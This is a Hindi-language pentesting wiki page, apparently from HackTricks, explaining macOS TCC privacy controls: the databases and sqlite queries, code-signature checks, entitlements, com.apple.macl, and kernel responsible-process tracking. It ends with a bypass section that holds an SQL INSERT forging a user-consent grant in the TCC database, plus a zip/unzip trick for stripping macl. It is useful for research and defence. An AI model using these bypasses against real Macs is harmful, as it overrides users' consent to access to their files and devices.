# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**बुनियादी जानकारी**

**TCC (पारदर्शिता, सहमति और नियंत्रण)** एक सुरक्षा प्रोटोकॉल है, जो ऐप्लिकेशन की अनुमतियों को नियंत्रित करने पर केंद्रित है। इसकी मुख्य भूमिका **लोकेशन सेवाओं, संपर्कों, फ़ोटो, माइक्रोफ़ोन, कैमरा, ऐक्सेसिबिलिटी और डिस्क की पूरी पहुँच** जैसी संवेदनशील सुविधाओं की सुरक्षा करना है। इन सुविधाओं तक ऐप की पहुँच देने से पहले उपयोगकर्ता की स्पष्ट सहमति अनिवार्य करके, TCC गोपनीयता और अपने डेटा पर उपयोगकर्ता का नियंत्रण बढ़ाता है।

जब ऐप्लिकेशन सुरक्षित सुविधाओं तक पहुँच का अनुरोध करते हैं, तब उपयोगकर्ताओं का सामना TCC से होता है। यह एक प्रॉम्प्ट के ज़रिए दिखाई देता है, जिसमें उपयोगकर्ता **पहुँच की अनुमति दे सकते हैं या उसे अस्वीकार कर सकते हैं**। इसके अलावा, TCC विशिष्ट फ़ाइलों तक पहुँच देने के लिए **फ़ाइलों को किसी ऐप्लिकेशन में खींचकर छोड़ने** जैसी उपयोगकर्ता की सीधी कार्रवाइयों को भी स्वीकार करता है, जिससे यह सुनिश्चित होता है कि ऐप्लिकेशन को केवल उन्हीं चीज़ों तक पहुँच मिले जिनकी स्पष्ट अनुमति दी गई है।

![TCC प्रॉम्प्ट का एक उदाहरण](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC** को `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` में स्थित **डेमन** संभालता है, और इसे `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` में कॉन्फ़िगर किया गया है (यह mach सेवा `com.apple.tccd.system` पंजीकृत करता है)।

हर लॉग-इन उपयोगकर्ता के लिए **यूज़र-मोड tccd** चलता है, जिसे `/System/Library/LaunchAgents/com.apple.tccd.plist` में परिभाषित किया गया है और जो mach सेवाएँ `com.apple.tccd` तथा `com.apple.usernotifications.delegate.com.apple.tccd` पंजीकृत करता है।

यहाँ आप tccd को सिस्टम और उपयोगकर्ता, दोनों के रूप में चलते हुए देख सकते हैं:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

अनुमतियाँ **पैरेंट ऐप्लिकेशन से विरासत में मिलती हैं** , और **अनुमतियों** को **Bundle ID** और **Developer ID** के आधार पर **ट्रैक** किया जाता है।

### <span class="translation-source-anchor" id="tcc-databases"></span>TCC डेटाबेस

अनुमतियाँ और अस्वीकृतियाँ फिर कुछ TCC डेटाबेस में संग्रहीत होती हैं:

- सिस्टम-व्यापी डेटाबेस **`/Library/Application Support/com.apple.TCC/TCC.db`** में है।
  - यह डेटाबेस **SIP द्वारा सुरक्षित** है, इसलिए इसमें केवल SIP को बायपास करके ही लिखा जा सकता है।
- प्रति-उपयोगकर्ता प्राथमिकताओं के लिए उपयोगकर्ता का TCC डेटाबेस **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** है।
  - यह डेटाबेस सुरक्षित है, इसलिए केवल Full Disk Access जैसी उच्च TCC विशेषाधिकार वाली प्रक्रियाएँ ही इसमें लिख सकती हैं (लेकिन यह SIP द्वारा सुरक्षित नहीं है)।

> [!WARNING]
> पिछले डेटाबेस **पढ़ने की पहुँच के लिए भी TCC द्वारा सुरक्षित** हैं। इसलिए आप अपने नियमित उपयोगकर्ता TCC डेटाबेस को **पढ़ नहीं पाएँगे** , जब तक कि आप उसे TCC विशेषाधिकार वाली प्रक्रिया से न पढ़ें।
>
> हालाँकि, याद रखें कि इन उच्च विशेषाधिकारों वाली प्रक्रिया (जैसे **FDA** या **`kTCCServiceEndpointSecurityClient`**) के पास उपयोगकर्ता के TCC डेटाबेस में लिखने की क्षमता होगी।

- लोकेशन सेवाओं तक **पहुँच** की अनुमति वाले क्लाइंट दर्शाने के लिए **तीसरा** TCC डेटाबेस **`/var/db/locationd/clients.plist`** में है।
- **`/Library/Application Support/com.apple.TCC/REG.db`** पंजीकृत TCC डेटाबेस पथों का रिकॉर्ड रखता है। पंजीकृत न होने पर जोड़ा गया उपयोगकर्ता डेटाबेस अस्वीकार किया जा सकता है; केवल इस पथ की जानकारी होने से किसी भी डेटाबेस तक पहुँच नहीं मिलती।<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** में प्रबंधित Privacy Preferences Policy Control (PPPC) निर्णय होते हैं। यदि किसी ऐप को प्रबंधित अनुमति मिली हो, लेकिन वह सामान्य `access` पंक्तियों में मौजूद न हो, तो इसे जाँचें।<sup>[[7]](#references)</sup>
- SIP-सुरक्षित फ़ाइल **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`** (लेकिन कोई भी इसे पढ़ सकता है) उन ऐप्लिकेशन की अनुमति-सूची है जिन्हें TCC अपवाद की आवश्यकता होती है।

> [!TIP]
> **iOS** का TCC डेटाबेस **`/private/var/mobile/Library/TCC/TCC.db`** में है

> [!TIP]
> **अधिसूचना केंद्र का UI** **सिस्टम TCC डेटाबेस में बदलाव** कर सकता है:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> हालाँकि, उपयोगकर्ता कमांड लाइन यूटिलिटी **`tccutil`** से **नियम रीसेट** कर सकते हैं; इसमें कोई प्रलेखित क्वेरी ऑपरेशन नहीं है।<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>डेटाबेस से क्वेरी करें

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> दोनों डेटाबेस की जाँच करके आप यह पता लगा सकते हैं कि किसी ऐप को किन अनुमतियों की अनुमति दी गई है, किन्हें निषिद्ध किया गया है, या किन अनुमतियों के लिए वह अनुरोध करेगा।

- **`service`** , TCC की **अनुमति** का स्ट्रिंग निरूपण है
- **`client`** , अनुमतियों वाले **बंडल ID** या **बाइनरी का पथ** को दर्शाता है
- **`client_type`** बताता है कि यह बंडल आइडेंटिफ़ायर (0) है या पूर्ण पथ (1)

<details>

<summary>अगर यह पूर्ण पथ है, तो निष्पादित कैसे करें</summary>

बस **`launctl load you_bin.plist`** चलाएँ, इस तरह की plist के साथ:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** के अलग-अलग मान हो सकते हैं: अस्वीकृत (0), अज्ञात (1), अनुमत (2), या सीमित (3)।
- **`auth_reason`** के मान ये हो सकते हैं: त्रुटि (1), उपयोगकर्ता की सहमति (2), उपयोगकर्ता द्वारा सेट किया गया (3), सिस्टम द्वारा सेट किया गया (4), सेवा नीति (5), MDM नीति (6), ओवरराइड नीति (7), उपयोग स्ट्रिंग अनुपलब्ध (8), प्रॉम्प्ट का समय समाप्त (9), प्रीफ़्लाइट अज्ञात (10), एंटाइटलमेंट (11), ऐप प्रकार नीति (12)
- **csreq** फ़ील्ड यह बताता है कि निष्पादित की जाने वाली बाइनरी की पुष्टि कैसे करें और TCC अनुमतियाँ कैसे दें:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- तालिका के **अन्य फ़ील्ड** के बारे में अधिक जानकारी के लिए, [**यह ब्लॉग पोस्ट देखें**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)।<sup>[[1]](#references)</sup>

आप `System Preferences --> Security & Privacy --> Privacy --> Files and Folders` में ऐप्स को **पहले से दी गई अनुमतियाँ** भी देख सकते हैं।

> [!TIP]
> उपयोगकर्ता **`tccutil`** का उपयोग करके नियम **रीसेट** कर सकते हैं, लेकिन ग्रांट की क्वेरी करने के लिए उन्हें डेटाबेस का निरीक्षण करना होगा।<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>TCC अनुमतियाँ रीसेट करें

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Apple Events के प्रेषक और लक्ष्य के ग्रांट की पहचान करें

Automation ग्रांट, **प्रेषक-से-लक्ष्य** का निर्णय होता है, हर ऐप को नियंत्रित करने की अनुमति नहीं। उपयोगकर्ता डेटाबेस तक पहुँच होने पर, नीचे दिए गए [Apple Events](macos-apple-events.md) या Finder वर्कफ़्लो आज़माने से पहले अनुमत प्रेषक/लक्ष्य जोड़ियों की गणना करें। `csreq` प्रेषक की पहचान करता है और `indirect_object_code_identity` लक्ष्य की पहचान करता है; किसी भी गैर-शून्य ब्लॉब को ऊपर बताई गई `csreq` विधि से डिकोड करें।<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>TCC हस्ताक्षर जाँच

TCC **डेटाबेस** ऐप्लिकेशन का **बंडल ID** संग्रहीत करता है, लेकिन यह **जानकारी** भी **संग्रहीत** करता है कि **हस्ताक्षर** के बारे में जानकारी **यह सुनिश्चित** करने के लिए कि अनुमति माँगने वाला ऐप सही है।

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> इसलिए, समान नाम और बंडल ID का इस्तेमाल करने वाले अन्य ऐप्स को दूसरे ऐप्स को दी गई अनुमतियों तक पहुँच नहीं मिलेगी।

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>एंटाइटलमेंट और TCC अनुमतियाँ

TCC की अनुमति **App Sandbox** की पाबंदियों को निष्प्रभावी नहीं करती। सैंडबॉक्स किए गए कैमरा क्लाइंट को `com.apple.security.device.camera` की ज़रूरत होती है; Apple Hardened Runtime ऐप्स के लिए भी यह क्षमता उपलब्ध कराता है। इनमें से कोई भी एंटाइटलमेंट उपयोगकर्ता की अलग सहमति माँगने वाले प्रॉम्प्ट को बायपास नहीं करता। यह न मानें कि हर ऐसे प्रोसेस के लिए सैंडबॉक्स एंटाइटलमेंट अनिवार्य है जो सैंडबॉक्स में नहीं है। अनुरोध विफल होने पर, एक्ज़ीक्यूटेबल के एंटाइटलमेंट और ज़िम्मेदार ऐप—दोनों की जाँच करें।<sup>[[8]](#references)[[9]](#references)</sup>

ध्यान दें कि एंटाइटलमेंट plist फ़ाइलें होती हैं और कोड सिग्नेचर का हिस्सा होती हैं। कोड सिग्नेचर में विशेष स्लॉट के ज़रिए इन्हें आगे हैश किया जाता है, और इन्हें या तो कर्नेल कोड कर्नेल में क्वेरी कर सकता है या यूज़र-मोड कोड `csops(#169)` या `csops_audittoken(#170)` का इस्तेमाल करके।

हालाँकि, ऐप्स को **पहुँच** के लिए **कुछ उपयोगकर्ता फ़ोल्डरों** की, जैसे `~/Desktop`, `~/Downloads` और `~/Documents`, किसी खास **एंटाइटलमेंट** की ज़रूरत **नहीं होती**। सिस्टम पारदर्शी रूप से पहुँच संभालता है और ज़रूरत पड़ने पर **उपयोगकर्ता से अनुमति माँगता है**।

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Apple के ऐप्स **प्रॉम्प्ट नहीं दिखाएँगे**। उनकी **एंटाइटलमेंट** सूची में **पहले से दी गई अनुमतियाँ** होती हैं, यानी वे **कभी पॉप-अप नहीं दिखाएँगे**, **और न ही** वे किसी **TCC डेटाबेस में** दिखाई देंगे। उदाहरण के लिए:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

इससे Calendar उपयोगकर्ता से रिमाइंडर, कैलेंडर और पता पुस्तिका तक पहुँचने की अनुमति नहीं माँगेगा।

> [!TIP]
> एंटाइटलमेंट के बारे में कुछ आधिकारिक दस्तावेज़ों के अलावा, एंटाइटलमेंट पर **दिलचस्प अनौपचारिक जानकारी भी** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl) मिल सकती है।

कुछ TCC अनुमतियाँ हैं: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... इन सभी को परिभाषित करने वाली कोई सार्वजनिक सूची नहीं है, लेकिन आप यह [**ज्ञात अनुमतियों की सूची**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service) देख सकते हैं।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>संवेदनशील, असुरक्षित स्थान

- $HOME (स्वयं)
- $HOME/.ssh, $HOME/.aws, आदि
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>उपयोगकर्ता का इरादा / com.apple.macl

जैसा कि पहले बताया गया है, **किसी फ़ाइल को खींचकर\&ऐप पर छोड़ने से ऐप को उस फ़ाइल तक पहुँच देना** संभव है। यह पहुँच किसी TCC डेटाबेस में दर्ज नहीं होगी, बल्कि **फ़ाइल की विशेषता** **विस्तारित** रूप में होगी। यह विशेषता अनुमत ऐप का **UUID संग्रहीत** करेगी:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> दिलचस्प बात यह है कि **`com.apple.macl`** विशेषता का प्रबंधन tccd नहीं, बल्कि **Sandbox** करता है।
>
> यह भी ध्यान दें कि अगर आप किसी ऐसी फ़ाइल को, जो आपके कंप्यूटर पर किसी ऐप के UUID को अनुमति देती है, किसी दूसरे कंप्यूटर पर ले जाते हैं, तो उस ऐप को पहुँच नहीं मिलेगी, क्योंकि उसी ऐप का UID अलग होगा।

अन्य विस्तारित एट्रिब्यूट की तरह विस्तारित एट्रिब्यूट `com.apple.macl` को **हटाया नहीं जा सकता** , क्योंकि यह **SIP द्वारा संरक्षित** है। हालाँकि, जैसा कि [**इस पोस्ट में समझाया गया है**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), फ़ाइल को **ज़िप** करके इसे निष्क्रिय करना संभव है, इसे **हटाकर** और फिर **अनज़िप** करके।<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>XNU ज़िम्मेदार प्रक्रिया तंत्र

macOS/iOS में, **ज़िम्मेदार प्रक्रिया** तंत्र एक महत्वपूर्ण सुरक्षा सुविधा है, जिसका उपयोग **TCC (पारदर्शिता, सहमति और नियंत्रण)** फ़्रेमवर्क और अन्य सुरक्षा प्रणालियाँ यह पता लगाने के लिए करती हैं कि प्रक्रियाओं की चाइल्ड शृंखलाओं के बावजूद, किसी कार्रवाई के लिए अंततः कौन-सी प्रक्रिया ज़िम्मेदार है।

जब TCC अनुमतियों (जैसे, कैमरा, माइक्रोफ़ोन, लोकेशन) की जाँच करता है, तो वह हमेशा अनुरोध करने वाली तत्काल प्रक्रिया की जाँच नहीं करता। इसके बजाय, वह **ज़िम्मेदार प्रक्रिया** की जाँच करता है—आम तौर पर वह GUI ऐप्लिकेशन जिसने कार्रवाई शुरू की, भले ही वास्तविक अनुरोध किसी सहायक प्रक्रिया या डेमन से आया हो।

किसी अनुरोध से वास्तव में संबद्ध ऐप की पहचान करने के लिए, संरक्षित कार्रवाई करते समय TCC के `AttributionChain` संदेशों को स्ट्रीम करें। यह केवल इसलिए सहायक एक्ज़ीक्यूटेबल को अनुमति देने से अधिक विश्वसनीय है कि उसी ने API कॉल किया था। रिपोर्ट की गई पहचान की तुलना संबंधित `access` पंक्ति में दिए गए बंडल ID या पाथ और हस्ताक्षर की आवश्यकता से करें।<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>ज़िम्मेदार प्रक्रिया कैसे निर्धारित होती है</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>प्रक्रिया संरचना के फ़ील्ड

XNU में हर प्रक्रिया दो प्रमुख UUID पहचानकर्ता रखती है:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: प्रक्रिया का अपना UUID (इसके Mach-O बाइनरी के `LC_UUID` लोड कमांड से)
- **`p_responsible_pid`**: ज़िम्मेदार प्रक्रिया का PID
- **`p_responsible_uuid`**: ज़िम्मेदार प्रक्रिया का UUID (उस प्रक्रिया के बाहर निकल जाने के बाद भी बना रहता है)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>ज़िम्मेदार प्रक्रिया कैसे निर्धारित होती है

1. **प्रक्रिया निर्माण के दौरान (Fork)**

जब `fork()` या `posix_spawn()` के ज़रिए कोई नई प्रक्रिया बनाई जाती है, तो उसे ज़िम्मेदार प्रक्रिया अपने पैरेंट से विरासत में मिलती है (`exec()` सिस्टम कॉल मौजूदा `proc` संरचना का पुनः उपयोग करता है, इसलिए वहाँ यह चरण दोहराया नहीं जाता):

**स्थान**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**मुख्य बिंदु:**
- चाइल्ड प्रक्रियाएँ अपने पैरेंट का `p_responsible_pid` **विरासत में प्राप्त करती हैं**
- इससे प्रक्रिया पदानुक्रम में **ज़िम्मेदारी की शृंखला** बनती है
- ज़िम्मेदार प्रक्रिया आम तौर पर मूल GUI ऐप्लिकेशन की ओर संकेत करती है

2. **मुख्य फ़ंक्शन: `proc_set_responsible_pid()`**

**स्थान**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**यह फ़ंक्शन क्या करता है:**
1. लक्ष्य प्रक्रिया में **ज़िम्मेदार PID सेट करता है**
2. `proc_find()` का उपयोग करके **ज़िम्मेदार प्रक्रिया खोजता है** (रेफ़रेंस काउंट बढ़ाता है)
3. ज़िम्मेदार प्रक्रिया के `p_uuid` से UUID को लक्ष्य प्रक्रिया के `p_responsible_uuid` में **कॉपी करता है**
4. `proc_rele()` से **रेफ़रेंस रिलीज़ करता है** (रेफ़रेंस काउंट घटाता है)

3. **PID और UUID दोनों क्यों संग्रहीत करें?**

दोहरी-संग्रहण व्यवस्था एक गंभीर समस्या का समाधान करती है:

| फ़ील्ड | उद्देश्य | समस्या | समाधान |
|-------|---------|---------|----------|
| `p_responsible_pid` | मौजूदा प्रक्रिया को तेज़ी से खोजना | प्रक्रिया समाप्त होने के बाद PID दोबारा उपयोग किया जा सकता है | सक्रिय प्रक्रिया खोजने के लिए उपयोग किया जाता है |
| `p_responsible_uuid` | स्थायी पहचान | प्रक्रिया समाप्त होने के बाद भी बना रहता है | सुरक्षा जाँच और ऑडिटिंग के लिए उपयोग किया जाता है |

**समस्या**: यदि बच्चे की प्रक्रिया से पहले ज़िम्मेदार प्रक्रिया समाप्त हो जाती है, तो PID दोबारा आवंटित होकर किसी बिल्कुल अलग प्रक्रिया को दिया जा सकता है।

**समाधान**: UUID अपरिवर्तनीय है और उस विशिष्ट बाइनरी की विशिष्ट पहचान करता है जो ज़िम्मेदार थी—उसके समाप्त होने के बाद भी।

### <span class="translation-source-anchor" id="process-creation-flow"></span>प्रक्रिया निर्माण प्रवाह

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>UUID का स्रोत: LC_UUID लोड कमांड

`p_uuid` में संग्रहीत UUID, **Mach-O एक्ज़ीक्यूटेबल के `LC_UUID` लोड कमांड** से आता है:

1. **कम्पाइलेशन का समय**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **निष्पादन समय**

**स्थान**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **प्रोसेस संरचना में संग्रहीत**

**स्थान**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**स्थान**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>TCC विशेषाधिकार-वृद्धि और बाईपास

### <span class="translation-source-anchor" id="insert-into-tcc"></span>TCC में प्रविष्टि डालना

यदि किसी समय आप TCC डेटाबेस पर लिखने की अनुमति प्राप्त कर लेते हैं, तो प्रविष्टि जोड़ने के लिए आप नीचे दिए गए तरीके का उपयोग कर सकते हैं (टिप्पणियाँ हटा दें):

<details>

<summary>TCC में प्रविष्टि डालने का उदाहरण</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>TCC पेलोड

यदि आप TCC की कुछ अनुमतियों वाले ऐप के अंदर पहुँचने में सफल रहे हैं, तो उनका दुरुपयोग करने के लिए TCC पेलोड वाला निम्न पेज देखें:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="apple-events"></span>Apple इवेंट्स

Apple इवेंट्स के बारे में यहाँ जानें:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>FDA तक Automation (Finder)\*

Automation अनुमति का TCC नाम है: **`kTCCServiceAppleEvents`**\
